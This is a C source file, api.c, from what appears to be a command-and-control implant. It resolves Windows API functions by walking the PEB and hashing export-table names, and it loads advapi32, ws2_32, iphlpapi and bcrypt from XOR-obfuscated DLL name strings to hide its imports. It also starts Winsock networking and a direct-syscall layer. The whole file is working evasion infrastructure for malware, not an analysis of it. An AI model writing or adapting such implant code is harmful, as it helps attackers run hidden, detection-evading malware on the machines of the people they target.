/*
 * api.c — resolve kernel32 and optional Windows module entry points from the
 * PEB and PE export tables.
 */

#define WIN32_LEAN_AND_MEAN

#include "api.h"

#include "ndll.h"

#include <stdatomic.h>
#include <stddef.h>

c2_win_api c2_wa;

static const uint8_t advapi32_name[] = {0x3b, 0x3e, 0x2c, 0x3b, 0x2a, 0x33,
                                        0x69, 0x68, 0x74, 0x3e, 0x36, 0x36};
static const uint8_t ws2_32_name[] = {0x2d, 0x29, 0x68, 0x05, 0x69,
                                      0x68, 0x74, 0x3e, 0x36, 0x36};
static const uint8_t iphlpapi_name[] = {0x33, 0x2a, 0x32, 0x36, 0x2a, 0x3b,
                                        0x2a, 0x33, 0x74, 0x3e, 0x36, 0x36};
static const uint8_t bcrypt_name[] = {0x38, 0x39, 0x28, 0x23, 0x2a,
                                      0x2e, 0x74, 0x3e, 0x36, 0x36};

static void *sym(void *base, uint32_t hash) {
  return c2_win_module_symbol_hash(base, hash, 0);
}

#define C2_API_RESOLVE(name, field, hash)                                      \
  do {                                                                         \
    c2_wa.field = sym(base, hash);                                             \
    if (c2_wa.field == NULL)                                                   \
      return -1;                                                               \
  } while (0);

static int resolve_kernel32(void *base) {
  C2_KERNEL32_APIS(C2_API_RESOLVE);
  return 0;
}

static int resolve_advapi32(void *base) {
  C2_ADVAPI32_APIS(C2_API_RESOLVE);
  return 0;
}

static int resolve_iphlpapi(void *base) {
  C2_IPHLPAPI_APIS(C2_API_RESOLVE);
  return 0;
}

static int resolve_ws2_32(void *base) {
  C2_WS2_32_APIS(C2_API_RESOLVE);
  return 0;
}

static int resolve_bcrypt(void *base) {
  C2_BCRYPT_APIS(C2_API_RESOLVE);
  return 0;
}

#undef C2_API_RESOLVE

NTSTATUS c2_win_bcrypt_gen_random(void *algorithm, unsigned char *buf,
                                  unsigned long len, unsigned long flags) {
  if (c2_win_api_ensure(C2_WIN_API_BCRYPT) != 0)
    return -1;
  if (c2_wa.bcrypt_gen_random == NULL)
    return -1;
  return c2_wa.bcrypt_gen_random(algorithm, buf, len, flags);
}

static atomic_int kernel32_state;
static atomic_int advapi32_state;
static atomic_int iphlpapi_state;
static atomic_int ws2_32_state;
static atomic_int bcrypt_state;

/* 0 = uninitialised, 1 = one thread resolving, 2 = ready, -1 = failed. */
typedef int (*group_load_fn)(void);

static int ensure_group(atomic_int *state, group_load_fn load) {
  int s = atomic_load_explicit(state, memory_order_acquire);
  if (s == 2)
    return 0;
  if (s == -1)
    return -1;
  int expected = 0;
  if (!atomic_compare_exchange_strong_explicit(
          state, &expected, 1, memory_order_acq_rel, memory_order_acquire)) {
    while ((s = atomic_load_explicit(state, memory_order_acquire)) == 1)
      ;
    return s == 2 ? 0 : -1;
  }
  int rc = load();
  atomic_store_explicit(state, rc == 0 ? 2 : -1, memory_order_release);
  return rc;
}

static int load_kernel32(void) {
  void *base = c2_win_module_find_hash(C2_HASH_MOD_KERNEL32);
  return base != NULL && resolve_kernel32(base) == 0 ? 0 : -1;
}

static int load_advapi32(void) {
  void *base = c2_win_module_load_xor(C2_HASH_MOD_ADVAPI32, advapi32_name,
                                      sizeof(advapi32_name), 0x5a);
  return base != NULL && resolve_advapi32(base) == 0 ? 0 : -1;
}

static int load_iphlpapi(void) {
  void *base = c2_win_module_load_xor(C2_HASH_MOD_IPHLPAPI, iphlpapi_name,
                                      sizeof(iphlpapi_name), 0x5a);
  return base != NULL && resolve_iphlpapi(base) == 0 ? 0 : -1;
}

static int load_ws2_32(void) {
  void *base = c2_win_module_load_xor(C2_HASH_MOD_WS2_32, ws2_32_name,
                                      sizeof(ws2_32_name), 0x5a);
  if (base == NULL || resolve_ws2_32(base) != 0)
    return -1;
  WSADATA data;
  return c2_wa.wsa_startup(MAKEWORD(2, 2), &data) == 0 ? 0 : -1;
}

static int load_bcrypt(void) {
  void *base = c2_win_module_load_xor(C2_HASH_MOD_BCRYPT, bcrypt_name,
                                      sizeof(bcrypt_name), 0x5a);
  return base != NULL && resolve_bcrypt(base) == 0 ? 0 : -1;
}

int c2_win_api_ensure(unsigned groups) {
  if ((groups & C2_WIN_API_KERNEL32) &&
      ensure_group(&kernel32_state, load_kernel32) != 0)
    return -1;
  if ((groups & C2_WIN_API_ADVAPI32) &&
      ensure_group(&advapi32_state, load_advapi32) != 0)
    return -1;
  if ((groups & C2_WIN_API_IPHLPAPI) &&
      ensure_group(&iphlpapi_state, load_iphlpapi) != 0)
    return -1;
  if ((groups & C2_WIN_API_WS2_32) &&
      ensure_group(&ws2_32_state, load_ws2_32) != 0)
    return -1;
  if ((groups & C2_WIN_API_BCRYPT) &&
      ensure_group(&bcrypt_state, load_bcrypt) != 0)
    return -1;
  return 0;
}

int c2_win_api_init(void) {
  int rc = c2_win_api_ensure(C2_WIN_API_KERNEL32);
  (void)c2_win_syscall_init();
  return rc;
}
